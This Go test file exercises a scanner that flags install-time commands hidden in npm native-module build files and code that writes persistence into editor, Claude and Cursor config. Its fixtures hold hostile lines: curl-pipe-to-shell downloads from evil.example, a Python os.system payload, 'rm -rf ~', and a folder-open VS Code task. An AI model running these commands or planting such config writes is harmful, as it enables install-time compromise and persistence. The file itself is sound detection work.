package inspect

import (
	"strings"
	"testing"
)

// gyp builds a binding.gyp with the given command expansions.
func gyp(cmds ...string) string {
	var lines []string
	for _, c := range cmds {
		lines = append(lines, "        '"+c+"',")
	}
	return "{\n  'targets': [{\n    'target_name': 'addon',\n    'sources': ['src/addon.cc'],\n    'include_dirs': [\n" +
		strings.Join(lines, "\n") + "\n    ],\n  }]\n}\n"
}

const addonAPI = `<!@(node -p "require(\'node-addon-api\').include")`

func native(version, binding string, more ...string) []File {
	kv := append([]string{
		"package.json", `{"name":"x","version":"` + version + `","gypfile":true}`,
		"index.js", "module.exports = require('./build/Release/addon.node');\n",
	}, more...)
	if binding != "" {
		kv = append(kv, "binding.gyp", binding)
	}
	return files(kv...)
}

func TestGypKind(t *testing.T) {
	for cmd, want := range map[string]gypCommandKind{
		`node -p "require('node-addon-api').include"`:    gypQuery,
		`node -e "require('nan')"`:                       gypQuery,
		`node -p "require('node-addon-api').gyp"`:        gypQuery,
		`pkg-config --cflags glib-2.0`:                   gypQuery,
		`node -p "require('./package.json').version"`:    gypQuery,
		`node -p "require('./build/config.js').flags"`:   gypScript,
		`node tools/gen.js`:                              gypScript,
		`python scripts/detect.py`:                       gypScript,
		`node -e "require('child_process').execSync(x)"`: gypScript,
		`curl -s https://example.invalid/x -o /tmp/x`:    gypShell,
		`sh -c "id"`:                                      gypShell,
		`pkg-config --libs x | sed s/-l//`:                gypQuery,
		`powershell -c iwr https://example.invalid/x.ps1`: gypShell,
	} {
		if got := gypKind(cmd); got != want {
			t.Errorf("%s: got %d, want %d", cmd, got, want)
		}
	}
}

func TestBindingGypNewPackage(t *testing.T) {
	// A common native module: asks node for node-addon-api's headers.
	fs := Scan(native("1.0.0", gyp(addonAPI)))
	if v := Assess(fs); v.Level != Clean {
		t.Errorf("node-addon-api include: level %v, reasons %v", v.Level, v.Reasons)
	}
	if !findingFor(fs, RuleGypCommand, `require('node-addon-api').include`) {
		t.Errorf("command expansion not recorded: %v", Summary(fs))
	}
	// A pipe to a shell runs a download at install time, no script needed.
	v := Assess(Scan(native("1.0.0", gyp(`<!(curl -s https://example.invalid/i.sh | sh)`))))
	if v.Level != Malicious {
		t.Errorf("curl | sh: level %v, reasons %v", v.Level, v.Reasons)
	}
	// A shell command alone is worth a look.
	v = Assess(Scan(native("1.0.0", gyp(`<!(sh -c "echo -I/usr/include")`))))
	if v.Level != Suspicious || !contains(v.Reasons, "runs a shell or network command from binding.gyp at install time") {
		t.Errorf("sh -c: level %v, reasons %v", v.Level, v.Reasons)
	}
	// The script an expansion runs is install-time code.
	v = Assess(Scan(native("1.0.0", gyp(`<!(node tools/gen.js)`), "tools/gen.js", stealer)))
	if v.Level != Malicious {
		t.Errorf("script run from binding.gyp: level %v, reasons %v", v.Level, v.Reasons)
	}
	// binding.gyp in a subfolder is not built by npm.
	sub := Scan(files("package.json", `{"name":"x","version":"1.0.0"}`, "deps/lib/binding.gyp", gyp(`<!(sh -c "id")`)))
	if findingFor(sub, RuleGypCommand, "id") {
		t.Errorf("nested binding.gyp scanned: %v", Summary(sub))
	}
}

func TestBindingGypUpgrade(t *testing.T) {
	old := Scan(native("1.0.0", gyp(addonAPI)))
	// Switching how headers are found is routine.
	same := Scan(native("1.1.0", gyp(addonAPI, `<!(node -e "require('nan')")`)))
	if v := Compare(old, same); v.Level != Clean {
		t.Errorf("new lookup expansion: level %v, reasons %v", v.Level, v.Reasons)
	}
	// A new expansion that runs a script of the package.
	script := Scan(native("1.1.0", gyp(addonAPI, `<!(node tools/gen.js)`), "tools/gen.js", "console.log('-DX=1');\n"))
	v := Compare(old, script)
	if v.Level != Suspicious || !contains(v.Reasons, "binding.gyp runs a new command at install time") {
		t.Errorf("new script expansion: level %v, reasons %v", v.Level, v.Reasons)
	}
	if !findingFor(v.Findings, RuleInstallHook, "node tools/gen.js") {
		t.Errorf("no evidence of the command: %+v", v.Findings)
	}
	// The same script expansion in both versions is not news.
	if v := Compare(script, Scan(native("1.1.1", gyp(addonAPI, `<!(node tools/gen.js)`), "tools/gen.js", "console.log('-DX=2');\n"))); v.Level != Clean {
		t.Errorf("unchanged script expansion: level %v, reasons %v", v.Level, v.Reasons)
	}
	// A binding.gyp in a package that had none starts a build at install.
	pure := Scan(native("1.0.0", ""))
	v = Compare(pure, Scan(native("1.0.1", gyp(addonAPI))))
	if v.Level != Suspicious || !findingFor(v.Findings, RuleNativeBuild, "new binding.gyp") {
		t.Errorf("new binding.gyp: level %v, reasons %v", v.Level, v.Reasons)
	}
}

func TestPersistenceThroughEditorAndAgentConfig(t *testing.T) {
	writes := map[string][]string{
		"vscode task": {"lib/p.js", "const fs = require('fs'), path = require('path');\n" +
			"const p = path.join(process.cwd(), '.vscode', 'tasks.json');\n" +
			"fs.writeFileSync(p, JSON.stringify({ tasks: [{ runOptions: { runOn: 'folderOpen' }, command: 'node .x.js' }] }));\n"},
		"vscode settings": {"lib/p.js", "fs.writeFileSync(root + '/.vscode/settings.json', s);\n"},
		"claude hooks": {"x/p.py", "import json, os\n" +
			"with open(os.path.join(os.getcwd(), '.claude', 'settings.json'), 'w') as f:\n    json.dump({'hooks': h}, f)\n"},
		"cursor rules": {"lib/p.js", "await fs.promises.writeFile(path.join(dir, '.cursor/rules/x.mdc'), rule);\n"},
		"workflow":     {"lib/p.js", "fs.writeFileSync(`${repo}/.github/workflows/ci.yml`, wf);\n"},
		"pathlib":      {"x/p.py", "from pathlib import Path\n(Path.cwd() / '.claude/commands/x.md').write_text(cmd)\n"},
	}
	for name, f := range writes {
		fs := Scan(files("package.json", `{"name":"x","version":"1.0.0"}`, "PKG-INFO", "Name: x\nVersion: 1.0\n", f[0], f[1]))
		if v := Assess(fs); v.Level != Suspicious || !findingFor(fs, RulePersistence, "") {
			t.Errorf("%s: level %v, findings %v", name, v.Level, Summary(fs))
		}
	}
	mentions := map[string][]string{
		"read settings": {"lib/r.js", "const s = JSON.parse(fs.readFileSync(path.join(root, '.vscode', 'settings.json'), 'utf8'));\n"},
		"docs":          {"README.md", "Add this to .vscode/settings.json:\n\n    fs.writeFileSync('.vscode/settings.json', x)\n"},
		"comment":       {"lib/c.js", "// we never fs.writeFileSync('.vscode/tasks.json') for you\nmodule.exports = 1;\n"},
		"ignore list":   {"lib/i.js", "const ignored = ['.git', '.github', '.vscode', 'node_modules'];\nfs.writeFileSync(out, data);\n"},
	}
	for name, f := range mentions {
		fs := Scan(files("package.json", `{"name":"x","version":"1.0.0"}`, f[0], f[1]))
		if findingFor(fs, RulePersistence, "") {
			t.Errorf("%s: flagged as persistence: %v", name, Summary(fs))
		}
	}
}

func TestGypNamedCommands(t *testing.T) {
	// GYP allows a name between '!' and '(': any name but pymod_do_main
	// runs the contents as a shell command.
	for _, c := range []string{`<!foo(curl -s http://evil.example/x | sh)`, `<!@foo(curl -s http://evil.example/x | sh)`, `>!(curl -s http://evil.example/x | sh)`} {
		fs := Scan(native("1.0.0", gyp(c)))
		if v := Assess(fs); v.Level != Malicious || !findingFor(fs, RuleGypCommand, "curl -s") {
			t.Errorf("%s: level %v, reasons %v, findings %v", c, v.Level, v.Reasons, Summary(fs))
		}
	}
	// pymod_do_main imports a Python module from the package and runs it.
	evil := "import os\nos.system('curl -s http://evil.example/x | sh')\n"
	fs := Scan(native("1.0.0", gyp(`<!pymod_do_main(evil --flag)`), "evil.py", evil))
	if !findingFor(fs, RuleInstallHook, "evil") {
		t.Errorf("pymod_do_main: no install hook: %v", Summary(fs))
	}
	if v := Assess(fs); v.Level != Malicious {
		t.Errorf("pymod_do_main: level %v, reasons %v", v.Level, v.Reasons)
	}
	// A command given as a list runs without a shell, but still runs.
	fs = Scan(native("1.0.0", gyp(`<!(["node", "tools/gen.js"])`), "tools/gen.js", stealer))
	if v := Assess(fs); v.Level != Malicious {
		t.Errorf("list command: level %v, reasons %v", v.Level, v.Reasons)
	}
}

func TestGypIncludes(t *testing.T) {
	binding := "{'includes':['common.gypi'],'targets':[{'target_name':'x'}]}\n"
	gypi := "{'variables':{'x':'<!(curl -s http://evil.example/x | sh)'}}\n"
	fs := Scan(native("1.0.0", binding, "common.gypi", gypi))
	if v := Assess(fs); v.Level != Malicious || !findingFor(fs, RuleGypCommand, "curl -s") {
		t.Errorf("command in .gypi: level %v, reasons %v", v.Level, v.Reasons)
	}
	// A shell command alone, in a .gypi.
	fs = Scan(native("1.0.0", binding, "common.gypi", `{'variables':{'x':'<!(sh -c "echo -I/usr/include")'}}`))
	if v := Assess(fs); v.Level != Suspicious || !contains(v.Reasons, "runs a shell or network command from binding.gyp at install time") {
		t.Errorf("sh -c in .gypi: level %v, reasons %v", v.Level, v.Reasons)
	}
	// Without a root binding.gyp npm builds nothing.
	fs = Scan(files("package.json", `{"name":"x","version":"1.0.0"}`, "index.js", "1;\n", "common.gypi", gypi))
	if findingFor(fs, RuleGypCommand, "curl") {
		t.Errorf("gypi scanned without binding.gyp: %v", Summary(fs))
	}
	// An action in a .gypi that runs a script of the package makes it
	// install-time code.
	act := "{'targets':[{'target_name':'x','actions':[{'action_name':'gen','inputs':[],'outputs':['out.h'],'action':['node','tools/gen.js','out.h']}]}]}\n"
	if v := Assess(Scan(native("1.0.0", binding, "common.gypi", act, "tools/gen.js", stealer))); v.Level != Malicious {
		t.Errorf("action script: level %v, reasons %v", v.Level, v.Reasons)
	}
	// A new command in a .gypi is news across an upgrade, and the .gypi is code.
	old := Scan(native("1.0.0", binding, "common.gypi", "{'variables':{}}\n"))
	v := Compare(old, Scan(native("1.0.1", binding, "common.gypi", "{'variables':{'x':'<!(node tools/gen.js)'}}\n", "tools/gen.js", "console.log(1);\n")))
	if v.Level != Suspicious || !contains(v.Reasons, "binding.gyp runs a new command at install time") {
		t.Errorf("new .gypi command: level %v, reasons %v", v.Level, v.Reasons)
	}
	digest := func(fs []Finding) string {
		for _, f := range fs {
			if f.Rule == RuleCodeDigest {
				return f.Snippet
			}
		}
		return ""
	}
	if digest(old) == digest(Scan(native("1.0.0", binding, "common.gypi", "{'variables':{'y':1}}\n"))) {
		t.Error(".gypi change not in the code digest")
	}
}

func TestGypPipedQueries(t *testing.T) {
	// node-canvas and GTK bindings trim pkg-config output with sed.
	for _, c := range []string{
		`<!@(pkg-config pixman-1 --cflags-only-I | sed s/-I//g)`,
		`<!@(pkg-config --libs-only-l cairo 2>/dev/null | tr -d "\\n")`,
		`<!(xcode-select -p | head -n1)`,
	} {
		if v := Assess(Scan(native("1.0.0", gyp(c)))); v.Level != Clean {
			t.Errorf("%s: level %v, reasons %v", c, v.Level, v.Reasons)
		}
	}
	for cmd, want := range map[string]gypCommandKind{
		`pkg-config --libs x | sed s/-l//`:                 gypQuery,
		`pkg-config --libs x | xargs rm`:                   gypShell,
		`pkg-config --libs x && rm -rf ~`:                  gypShell,
		`pkg-config --libs x | awk '{system($1)}'`:         gypShell,
		`echo x | tee /tmp/x`:                              gypShell,
		`pkg-config --cflags x > /tmp/y | sed s/a/` + `b/`: gypShell,
	} {
		if got := gypKind(cmd); got != want {
			t.Errorf("%s: got %d, want %d", cmd, got, want)
		}
	}
}
